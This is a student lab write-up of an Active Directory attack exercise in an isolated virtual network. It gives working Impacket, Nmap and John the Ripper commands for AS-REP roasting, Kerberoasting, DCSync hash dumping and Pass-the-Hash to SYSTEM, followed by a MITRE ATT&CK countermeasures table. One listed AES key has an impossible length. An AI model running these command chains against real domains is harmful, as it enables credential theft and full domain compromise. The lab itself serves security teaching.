# Active Directory Attack Lab — Ethical Hacking TP

> **Full penetration testing lab** targeting a Windows Active Directory environment.  
> Covers reconnaissance, protocol analysis, credential attacks (AS-REP Roasting, Kerberoasting, Pass-the-Hash, DCSync), and defensive countermeasures mapped to the MITRE ATT&CK framework.

---

## Lab Architecture

| Machine | OS | IP | Role |
|---------|----|----|------|
| **DC01** | Windows Server 2022 | 10.10.10.10 | Domain Controller (`tp.local`) |
| **SRV01** | Windows Server 2022 | 10.10.10.20 | File Server (domain-joined) |
| **Kali** | Kali Linux 2026.2 | 10.10.10.100 | Attacker |

**Network:** Isolated VirtualBox host-only adapter (10.10.10.0/24) — no internet exposure.

### Active Directory Configuration

| Account | Purpose | Misconfiguration |
|---------|---------|-----------------|
| `etudiant` | Standard domain user | None (attack pivot account) |
| `asrep_user` | AS-REP Roasting target | `DONT_REQUIRE_PREAUTH` enabled |
| `svc_sql` | Kerberoasting target | SPN: `MSSQLSvc/SRV01.tp.local:1433` |
| `dcsync_user` | DCSync target | `Replicating Directory Changes` ACL |

### Lab Setup Screenshots

<p align="center">
  <img src="screenshots/dc01_ad_accounts.png" width="700" alt="DC01 AD Accounts"/>
  <br><em>DC01 — Active Directory accounts configured</em>
</p>

<p align="center">
  <img src="screenshots/srv01_config_done.png" width="700" alt="SRV01 Configuration"/>
  <br><em>SRV01 — File server joined to tp.local domain</em>
</p>

<p align="center">
  <img src="screenshots/kali_config_done.png" width="700" alt="Kali Configuration"/>
  <br><em>Kali — Attacker machine with Impacket toolkit</em>
</p>

---

## Partie 1 — Reconnaissance

### 1.1 Network Scanning (Nmap)

TCP scan of the domain controller and file server to identify exposed services.

```bash
nmap -sT -sV -p- 10.10.10.10 10.10.10.20
```

**Findings on DC01:**
| Port | Service |
|------|---------|
| 88/tcp | Kerberos |
| 135/tcp | MSRPC |
| 389/tcp | LDAP |
| 445/tcp | SMB |
| 636/tcp | LDAPS |

**Findings on SRV01:**
| Port | Service |
|------|---------|
| 135/tcp | MSRPC |
| 445/tcp | SMB |

<p align="center">
  <img src="screenshots/partie1_nmap.png" width="700" alt="Nmap Scan Results"/>
  <br><em>Nmap TCP scan — open ports on DC01 and SRV01</em>
</p>

### 1.2 Active Directory Enumeration

Using Impacket to enumerate AD users, SPNs, and accounts without Kerberos pre-authentication.

```bash
# Enumerate all domain users
impacket-GetADUsers tp.local/etudiant -dc-ip 10.10.10.10 -all

# Find accounts with SPNs (Kerberoastable)
impacket-GetUserSPNs tp.local/etudiant -dc-ip 10.10.10.10

# Find accounts without pre-authentication (AS-REP Roastable)
impacket-GetNPUsers tp.local/ -usersfile users.txt -no-pass -dc-ip 10.10.10.10
```

**Results:**
- **7 domain accounts** enumerated (Administrator, Guest, krbtgt, etudiant, asrep_user, svc_sql, dcsync_user)
- **svc_sql** has SPN `MSSQLSvc/SRV01.tp.local:1433` → Kerberoastable
- **asrep_user** has `DONT_REQUIRE_PREAUTH` → AS-REP Roastable

<p align="center">
  <img src="screenshots/partie1_getadusers2.png" width="700" alt="GetADUsers"/>
  <br><em>Impacket GetADUsers — 7 domain accounts enumerated</em>
</p>

<p align="center">
  <img src="screenshots/partie1_spn_npusers.png" width="700" alt="SPN and NP Users"/>
  <br><em>GetUserSPNs (svc_sql with MSSQLSvc SPN) and GetNPUsers (asrep_user vulnerable)</em>
</p>

### 1.3 SMB Share Enumeration

```bash
impacket-smbclient tp.local/etudiant@SRV01.tp.local -dc-ip 10.10.10.10
```

**Shares discovered:** `ADMIN$`, `C$`, `Confidentiel`, `IPC$`, `Partage`

Accessed the `Partage` share and retrieved `flag.txt`:

```
FLAG{SMB_SHARE_FOUND}
```

<p align="center">
  <img src="screenshots/partie1_smb_flag.png" width="700" alt="SMB Flag"/>
  <br><em>SMB enumeration — flag.txt recovered from Partage share</em>
</p>

---

## Partie 2 — Protocol Analysis

Captured network traffic during a Kerberos TGT request using `tcpdump`, then analyzed with `tshark`.

```bash
# Capture traffic
sudo tcpdump -i eth0 -c 100 -w /tmp/cap.pcap host 10.10.10.10 &

# Generate Kerberos AS exchange
impacket-getTGT tp.local/etudiant -dc-ip 10.10.10.10

# Analyze captured packets
tshark -r /tmp/cap.pcap -Y kerberos
tshark -r /tmp/cap.pcap -q -z io,phs
```

### Kerberos AS Exchange Observed

| # | Direction | Packet | Description |
|---|-----------|--------|-------------|
| 1 | Client → DC | AS-REQ | Initial authentication request (no pre-auth) |
| 2 | DC → Client | KRB Error | `KRB5KDC_ERR_PREAUTH_REQUIRED` |
| 3 | Client → DC | AS-REQ | Re-sent with encrypted timestamp (pre-auth) |
| 4 | DC → Client | AS-REP | TGT granted, saved as `etudiant.ccache` |

**Protocol Hierarchy:** 26 frames — 8 ARP, 18 TCP, 4 Kerberos (2391 bytes)

<p align="center">
  <img src="screenshots/partie2_kerberos.png" width="700" alt="Kerberos Capture"/>
  <br><em>tshark — Kerberos AS-REQ/AS-REP exchange captured</em>
</p>

<p align="center">
  <img src="screenshots/partie2_protocols.png" width="700" alt="Protocol Hierarchy"/>
  <br><em>Protocol hierarchy statistics — Kerberos over TCP</em>
</p>

---

## Partie 3 — AS-REP Roasting

Exploiting `asrep_user` which has Kerberos pre-authentication disabled (`DONT_REQUIRE_PREAUTH`).

### 3.1 Hash Extraction

```bash
impacket-GetNPUsers tp.local/ -usersfile users.txt -no-pass \
  -dc-ip 10.10.10.10 -format hashcat -outputfile asrep2.txt
```

Captured AS-REP hash:
```
$krb5asrep$23$asrep_user@TP.LOCAL:...
```

<p align="center">
  <img src="screenshots/partie3_asrep.png" width="700" alt="AS-REP Hash"/>
  <br><em>GetNPUsers — AS-REP hash extracted for asrep_user</em>
</p>

### 3.2 Offline Cracking

```bash
john --wordlist=wordlist2.txt asrep2.txt --format=krb5asrep
```

**Result:** Password cracked → `P@ssw0rd2026`

```
john --show asrep2.txt
$krb5asrep$23$asrep_user@TP.LOCAL:P@ssw0rd2026
1 password hash cracked, 0 left
```

<p align="center">
  <img src="screenshots/partie3_final.png" width="700" alt="AS-REP Cracked"/>
  <br><em>John the Ripper — AS-REP hash cracked successfully</em>
</p>

### 3.3 Validation

Authenticated to SRV01 SMB shares using cracked credentials:

```bash
impacket-smbclient tp.local/asrep_user:P@ssw0rd2026@SRV01.tp.local
```

<p align="center">
  <img src="screenshots/partie5_crack.png" width="700" alt="SMB Validation"/>
  <br><em>SMB access validated with cracked asrep_user credentials</em>
</p>

---

## Partie 4 — Pass-the-Hash

Using the Administrator's NTLM hash (obtained via DCSync in Partie 6) to authenticate without knowing the plaintext password.

### 4.1 PsExec with NTLM Hash

```bash
impacket-psexec -hashes aad3b435b51404eeaad3b435b51404ee:65abc3ba5663c1792aaa0ecc9aeb6912 \
  tp.local/Administrator@10.10.10.10 whoami
```

**Result:** `nt authority\system` — full SYSTEM access on the domain controller.

<p align="center">
  <img src="screenshots/partie4_pth_clean.png" width="700" alt="Pass the Hash"/>
  <br><em>PsExec Pass-the-Hash — SYSTEM shell on DC01</em>
</p>

**Attack Chain:**  
DCSync extracts hash → PsExec uses hash → SYSTEM on DC → Full domain compromise

---

## Partie 5 — Kerberoasting

Targeting `svc_sql` which has an SPN registered (`MSSQLSvc/SRV01.tp.local:1433`).

### 5.1 TGS Hash Extraction

```bash
impacket-GetUserSPNs tp.local/etudiant -dc-ip 10.10.10.10 -request \
  -outputfile kerb2.txt
```

Captured TGS-REP hash:
```
$krb5tgs$23$*svc_sql$TP.LOCAL$MSSQLSvc/SRV01.tp.local~1433*$...
```

<p align="center">
  <img src="screenshots/partie5_kerberoast.png" width="700" alt="Kerberoast Hash"/>
  <br><em>GetUserSPNs — TGS hash extracted for svc_sql</em>
</p>

### 5.2 Offline Cracking

```bash
john --wordlist=wordlist2.txt kerb2.txt --format=krb5tgs
```

**Result:** Password cracked → `P@ssw0rd2026`

```
1 password hash cracked, 0 left
```

<p align="center">
  <img src="screenshots/partie5_crack.png" width="700" alt="Kerberoast Cracked"/>
  <br><em>John the Ripper — TGS hash cracked for svc_sql</em>
</p>

---

## Partie 6 — DCSync

Exploiting `dcsync_user` which has `Replicating Directory Changes` permissions on the domain — simulating a rogue domain controller to extract all password hashes.

### 6.1 Credential Dump

```bash
impacket-secretsdump tp.local/dcsync_user@10.10.10.10 -just-dc-user Administrator
```

**Extracted Administrator credentials:**

| Type | Value |
|------|-------|
| NTLM Hash | `aad3b435b51404eeaad3b435b51404ee:65abc3ba5663c1792aaa0ecc9aeb6912` |
| AES-256 | `a2ba261aca26f807a87f96719d5c3d4e04a9d049feb97d026751dd54b47556b80` |

<p align="center">
  <img src="screenshots/partie6_dcsync2.png" width="700" alt="DCSync"/>
  <br><em>secretsdump DCSync — Administrator NTLM hash extracted</em>
</p>

---

## Partie 7 — Countermeasures (MITRE ATT&CK)

| Technique | MITRE ID | Attack | Countermeasure |
|-----------|----------|--------|----------------|
| AS-REP Roasting | [T1558.004](https://attack.mitre.org/techniques/T1558/004/) | GetNPUsers → offline crack | Enable Kerberos pre-authentication for all accounts. Use passwords > 25 characters. Monitor Event ID 4768 with error code 0x17. |
| Pass-the-Hash | [T1550.002](https://attack.mitre.org/techniques/T1550/002/) | PsExec with NTLM hash | Disable NTLM, enforce Kerberos. Enable Credential Guard. Restrict privileged accounts. Monitor Event ID 4624 type 3 with NTLM. |
| Service Execution | [T1569.002](https://attack.mitre.org/techniques/T1569/002/) | Remote execution via PsExec | Restrict remote admin access. Monitor service creation (Event ID 7045). Disable ADMIN$ on non-DCs. Use LAPS. |
| Kerberoasting | [T1558.003](https://attack.mitre.org/techniques/T1558/003/) | GetUserSPNs → offline crack | Use long passwords for service accounts (> 25 chars, gMSA preferred). AES-only encryption (disable RC4). Monitor Event ID 4769 with encryption type 0x17. |
| DCSync | [T1003.006](https://attack.mitre.org/techniques/T1003/006/) | secretsdump replication | Restrict "Replicating Directory Changes" rights. Monitor Event ID 4662 with replication GUIDs. Regular ACL audits. Implement AD tiering model. |

---

## Attack Chain Summary

```
Reconnaissance (nmap, LDAP enum)
        │
        ├──► AS-REP Roasting ──► Crack asrep_user password
        │
        ├──► Kerberoasting ──► Crack svc_sql password
        │
        └──► DCSync (dcsync_user) ──► Extract Administrator NTLM hash
                                              │
                                              └──► Pass-the-Hash ──► SYSTEM on DC01
                                                        │
                                                        └──► Full Domain Compromise
```

---

## Tools Used

| Tool | Purpose |
|------|---------|
| **Nmap** | Network reconnaissance and port scanning |
| **Impacket** | AD enumeration, credential attacks, remote execution |
| **John the Ripper** | Offline password hash cracking |
| **tcpdump / tshark** | Network protocol capture and analysis |

---

## References

- [MITRE ATT&CK — Credential Access](https://attack.mitre.org/tactics/TA0006/)
- [Impacket Documentation](https://github.com/fortra/impacket)
- [HackTricks — Active Directory Attacks](https://book.hacktricks.xyz/windows-hardening/active-directory-methodology)

---

> **Disclaimer:** This project was conducted in an isolated virtual lab environment for educational purposes only, as part of an ethical hacking course assignment.
